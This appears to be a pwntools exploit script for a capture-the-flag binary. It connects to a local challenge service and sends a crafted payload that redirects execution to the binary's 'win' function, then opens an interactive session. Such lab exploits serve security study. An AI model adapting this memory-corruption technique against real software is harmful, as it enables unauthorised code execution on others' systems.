from pwn import *

binary_name = "./chall"
remote_name = "localhost"
remote_port = 10002
libc_name = "libc.so.6"

context.terminal = ["tmux", "splitw", "-h"]

REMOTE = 0
LOCAL = 1
DEBUG = 2


def conn(exploit_target=0):
    if exploit_target == 0:
        return remote(remote_name, remote_port)

    if exploit_target == 1:
        return process(binary_name)

    if exploit_target == 2:
        return gdb.debug(
            binary_name,
            gdbscript="""
        b main
        c
        """,
        )

    return remote(remote_name, remote_port)


io = conn(exploit_target=REMOTE)

elf = ELF(binary_name)
# libc = ELF(libc_name)

# rop = ROP(elf)
# pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address


io.sendlineafter(b": ", b"0")

payload = p64(elf.symbols["win"] + 1)
payload += b"a" * (0x18 - len(payload))
payload += p32(0x20 + 0x8)
io.sendlineafter(b": ", payload)


io.interactive()


# while True:
#     io = conn(exploit_target=0)
#     if exploit():
#         io.close()
#         continue
#     io.interactive()
#     break
